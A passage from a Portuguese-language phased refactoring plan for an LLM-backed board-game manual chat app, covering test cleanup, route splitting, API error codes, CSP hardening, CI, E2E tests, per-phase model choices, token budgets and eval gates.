da sessão vira o custo da fase.

**Checagem a cada 2 fases (decisão de 2026-12-09):** depois das Fases 2, 4, 6, 8 e 10, eu rodo
na branch da fase, por conta própria (sem confiar só no relatório da sessão), `npm test`,
`npm run typecheck` e `npm run knip`, e comparo a lista de testes com a da checagem anterior.
**Na Fase 7** a checagem é maior: além disso, `npm run build` e uma revisão do projeto contra este
plano (algo ficou diferente do planejado? item esquecido, arquivo que mudou de lugar, decisão que
não foi seguida?). Só depois dela entra o E2E (Fase 7.5) e a Fase 8. Custo: ~10–20k por checagem
(~40k a da Fase 7), sem evals.

**Modelo:** "Sonnet" = pode rodar com o modelo mais barato (Sonnet 5.5). "Opus" = recomendo o
modelo maior, porque um erro ali passa nos testes e quebra algo caro (cache do prompt, id do
experimento, segurança). Haiku não recomendo para nenhuma fase: as regras de TDD do CLAUDE.md
(ver o teste falhar, nunca enfraquecer teste) exigem julgamento em todas.

| Fase | Itens | Modelo | Tokens (estim.) | Evals pagos |
|---|---|---|---|---|
| 1 | Limpeza: B1, M1, B4 + knip | Sonnet | ~75k | não |
| 2 | Testes organizados: M4, M5 | Sonnet | ~65k | não |
| 3 | Fonte única: M2, M8 | Sonnet | ~95k | não |
| 4 | Teste dourado da rota (A4, parte 1) | Opus | ~40k | não |
| 5 | Dividir `handleChat` (A4, parte 2) | Opus | ~110k | não (sim se o dourado mudar) |
| 6 | Erros da API com `code`: A2 | Sonnet | ~50k | não |
| 7 | Servidor: A3, M7 | Opus | ~75k | não |
| 7.5 | E2E mínimo (smoke) antes do CSP | Opus | ~70k | não |
| 8 | Segurança: A1 com nonce | Opus | ~130k | não |
| 9 | CI: A5 (build, ESLint, Storybook) | Sonnet | ~90k | não |
| 10 | Ferramentas: M3 (opção A), M6 | Sonnet | ~50k | não |
| 11 | Opcionais: B2, B5 | Opus (B2) / Sonnet (B5) | ~35k–75k | não (se o hash não mudar) |
| 12 | E2E completo (depois da refatoração) | Sonnet | ~60k | não |
| — | Checagens a cada 2 fases (eu) | — | ~100k no total | não |
| — | B3 adiado (D12) | — | (~30k quando vier) | — |
| | **Total** | | **~1,05M–1,09M** | **nenhum previsto** |

Os números acima são só o trabalho de cada fase. Medido nas Fases 1 e 2: toda sessão nova tem
ainda **~55k fixos** (ferramentas, instruções, MCP), então o contexto final de cada sessão fica
perto de "estimativa + 55k".

Se usar Sonnet nas fases marcadas, o número de tokens fica parecido (um pouco maior, ele costuma
precisar de mais idas e voltas), mas o preço por token é menor. Nas fases "Opus", se quiser
economizar mesmo assim: executar com Sonnet e **revisar o diff com Opus** antes do commit
(~15–25k a mais por fase) é um meio-termo aceitável nas Fases 6 e 7; nas 4, 5 e 8, não.

### Fase 1 · Limpeza sem risco (Sonnet, ~75k)
- B1: corrigir comentários da tabela do B1.
- M1: apagar o código morto da tabela do M1 e os testes que só existem para ele (D6); redirecionar
  para a API viva os testes de comportamento ainda útil (`posthogRetrievalFlag` →
  `posthogFlags` + `retrievalModeOf`; `FRIENDLY_ERRORS` importado de `friendly-errors.ts`).
- D7: teste novo (vermelho antes) de "Esquecer chave" para os 3 provedores; depois apagar os wrappers.
- B4: declarar `@next/env` e `@ai-sdk/provider`; `knip.json` com os falsos positivos; `npm run knip`
  sem achados. (O passo do knip no CI entra na Fase 9, junto com o resto do CI.)
- **Parada:** lista de testes apagados e contagem final de testes.
- Perguntas possíveis no meio: se o knip achar algo novo que pareça usado por fora do código
  (ex.: chamado pelo app Android ou por um comando manual).

### Fase 2 · Testes organizados (Sonnet, ~65k)
- M5: `tests/helpers/chat.ts` e os 6 arquivos importando dele, sem mudar asserções.
- M4: `git mv` de `tests/ui/*` de `lib/ui` para `tests/lib/ui/`; `auto-scroll` para
  `tests/components/chat/`; ajustar `vitest.config.ts` se preciso e a menção no CLAUDE.md.
- **Parada:** mesma contagem de testes da Fase 1 (nenhum teste some nem aparece).

### Fase 3 · Fonte única (Sonnet, ~95k)
- M2: `lib/core/models.ts` (catálogo com preço e custo medido à mão, D8), `lib/core/api.ts`
  (`API_KEY_HEADER`, `textOfParts`), tipos `RetrievalMode`/`RetrieverKind`, `topK` único,
  `emptyToUndefined` no `env.ts`, texto do `questionTooLong` a partir de `MAX_QUESTION_CHARS`.
- M8: `friendlyErrorKind`.
- **Pergunta possível:** se o teste novo achar um modelo na tela sem preço (ou o inverso), qual
  dos dois vale.

### Fase 4 · Teste dourado da rota (Opus, ~40k)
- Só o teste de caracterização do A4 (2 modos × 3 provedores, valor fixo escrito no teste).
  Ele passa no código atual por definição; para provar que consegue quebrar, mostrar que ele
  falha ao mudar 1 caractere do bloco do manual numa cópia descartada.
- **Parada:** o teste fica no repositório como rede de segurança das Fases 5, 6 e 8.

### Fase 5 · Dividir `handleChat` (Opus, ~110k)
- Extrações do A4 (`chat-request.ts`, `chat-messages.ts`, `chat-metrics.ts`, `log.ts`), parse do
  corpo uma vez só, miudezas do arquivo; mover testes para os módulos novos (D4).
- **Trava:** se o teste dourado precisar mudar, parar e perguntar (exigiria evals).

### Fase 6 · Erros da API com `code` (Sonnet, ~50k)
- A2 com o contrato novo (D3): `invalid_request`, `game_not_found`, `manual_unavailable`,
  `internal_error`, nos dois idiomas; README e README.en com a tabela de `code`.
- **Effort da OpenAI (achado da Fase 4, aprovado em 2026-12-09):** `lib/llm/provider.ts:78` manda o
  `effort` cru como `reasoningEffort` (inclusive `xhigh`/`max`). Criar tabela de tradução como a do
  Gemini, com os valores aceitos pelos modelos OpenAI do catálogo (conferir na documentação pública).
  Teste antes; o teste dourado muda só no caso openai × xhigh, mudança intencional e aprovada.
  Não muda o texto do prompt: sem evals. ~10–15k a mais.
  **Resultado:** a documentação da OpenAI e o `@ai-sdk/openai` mostram que `gpt-6-luna` e
  `gpt-6.1-terra` aceitam `none`/`low`/`medium`/`high`/`xhigh`/`max`, então não houve tabela (seria
  identidade); ficou um teste que documenta isso. **Pendência:** se entrar no catálogo um modelo
  OpenAI que rejeite `xhigh`/`max` (ex.: `gpt-5.x`), criar a tabela como a do Gemini.
- **Parada:** a lista de `code` vai também para a sessão do app Android (outro repositório; eu
  só aviso, não mexo nele).

### Fase 7 · Servidor (Opus, ~75k)
- A3: limite no cache das flags. M7: variáveis do PostHog pelo `env.ts`, um segredo só, id anônimo
  calculado uma vez, `getStore()` para as páginas.
- **Trava:** o id anônimo de um mesmo visitante tem que continuar **idêntico** ao de hoje (senão o
  experimento 001 mistura variantes); teste com valor fixo antes de mexer.

**Checagem da Fase 7:** testes, typecheck, knip, `npm run build` e revisão do projeto contra
este plano (ver "Checagem a cada 2 fases").

**Resultado da checagem da Fase 7 (2026-12-09, branch `claude/vigorous-elbakyan-79600b`):** 1358 testes
+ 6 todo, typecheck, knip e `npm run build` verdes; teste dourado e id anônimo intactos; Fases 1–7
feitas como planejado (só o `scripts/buscar.ts` segue com SDK próprio, previsto para a Fase 10).
Achados menores, para a Fase 11 (B5): duas versões de `@ai-sdk/provider-utils` (3.0.45 e 3.0.48,
a do `@ai-sdk/google`) que geram o aviso "Critical dependency" no build; o README.en não tem a seção
"Próximos passos" do README (já era assim antes da refatoração).
Achado da Fase 7.5: o AI SDK avisa "System messages in the prompt or messages fields can be a
security risk" a cada resposta (vem do `cacheableSystemMessage`, que põe o system em `messages` para
o cache). Hoje é só aviso; se uma versão futura do SDK passar a recusar, o chat quebra. Avaliar
`allowSystemInMessages: true` explícito (não muda o prompt; o teste dourado confirma).

### Fase 7.5 · E2E mínimo antes do CSP (Opus, ~70k)
- Por que antes da Fase 8: um CSP errado bloqueia script no navegador e **todos** os testes de
  unidade e de componente continuam passando. Só um teste no navegador pega isso.
- Playwright contra `npm run build && npm run start` (o build passa a ser testado também).
- Modelo falso no lugar do LLM (nenhum token de LLM gasto); a troca acontece só no
  `lib/server/container.ts`, por uma variável de ambiente que só vale fora de produção.
- Fluxo smoke: home → abrir um jogo → fazer uma pergunta → resposta chega em streaming com
  citação de página; e nenhum erro no console do navegador. Os dois idiomas.
- Manual de teste versionado (não depender de `manuais/*`, que é só local).
- Script `npm run test:e2e`; ainda fora do CI (entra na Fase 9).
- **Pergunta possível:** qual manual usar como fixture, se nenhum versionado servir.

### Fase 8 · Segurança com nonce (Opus, ~130k)
- A1: middleware compõe o `next-intl` com a geração do nonce; CSP com `'nonce-…'` e
  `'strict-dynamic'`; `force-static`/`dynamicParams` ajustados nas páginas (jogo inexistente
  continua 404); demais cabeçalhos; Markdown sem `<img>` com comentário apontando o D2.
- Verificar no navegador (`npm run build && npm run start`): catálogo, chat com resposta em
  streaming, troca de idioma, PostHog carregando, nenhum erro de CSP no console.
- **Gatilho do D12:** medir o tempo de resposta das páginas dinâmicas; se a leitura dos manuais
  aparecer como custo, propor o B3 nesta hora.
- O E2E da Fase 7.5 tem que continuar verde (é a principal rede desta fase).
- Perguntas possíveis no meio: se o PostHog ou a fonte precisarem de alguma origem extra na CSP.

### Fase 9 · CI (Sonnet, ~90k)
- `npm run build`, `npm run lint` (ESLint 9 + `eslint-config-next`), `npm run build-storybook` e
  `npm run knip` no CI, mais o `npm run test:e2e` da Fase 7.5; CONTRIBUTING.md/.en.md com o `lint`.
- Correções do lint em commits separados por tipo.
- **Pergunta provável:** se o lint achar muitos avisos (ex.: mais de 50), se corrijo todos agora
  ou desligo regras específicas com justificativa.

### Fase 10 · Ferramentas (Sonnet, ~50k)
- M3 opção A: `lib/llm/embedding-provider.ts` sem `server-only`, `buscar.ts` e `container.ts`
  usando ele, exceção escrita no CLAUDE.md ("SDK de provedor só em `lib/llm/provider.ts` e, para
  embeddings usados também por scripts, `lib/llm/embedding-provider.ts`").
- M6: relatório dos evals com modelo e variante vindos do servidor; `EVAL_CONCURRENCY` validado.
  Testes com `fetch` falso: nenhum token gasto.

### Fase 11 · Opcionais (~35k–75k)
- B2 (Opus): prompt montado das partes, com o hash fixo no teste. **Se o hash mudar: parar.**
- B5 (Sonnet): `contrast.ts` para `tests/helpers/`; dividir `lintManual` só se você quiser.

### Fase 12 · E2E completo (Sonnet, ~60k)
- Depois da refatoração, sobre a base da Fase 7.5: erro amigável (sem chave, limite atingido,
  pergunta longa demais), salvar e esquecer a chave no painel (falta teste na tela completa),
  troca de idioma, jogo inexistente dá 404, mobile (viewport pequeno).
- Sempre com modelo falso; nenhum eval pago.

### Evals

Nenhum item foi desenhado para mudar o que vai para o modelo. Dois itens têm uma trava explícita:

- **A4:** teste dourado do prompt completo (mensagens + `providerOptions`) para os 2 modos × 3 provedores.
- **B2:** hash do texto do system prompt.

Se qualquer um desses mudar, o passo para e precisa de evals antes do commit
(`npm run eval` com o modelo padrão e `RETRIEVAL_MODE` `full_context` e `rag`; com o Haiku 5.5
custa poucos centavos de dólar por rodada, mas gasta tokens: **perguntar antes**, como diz o PLANO).
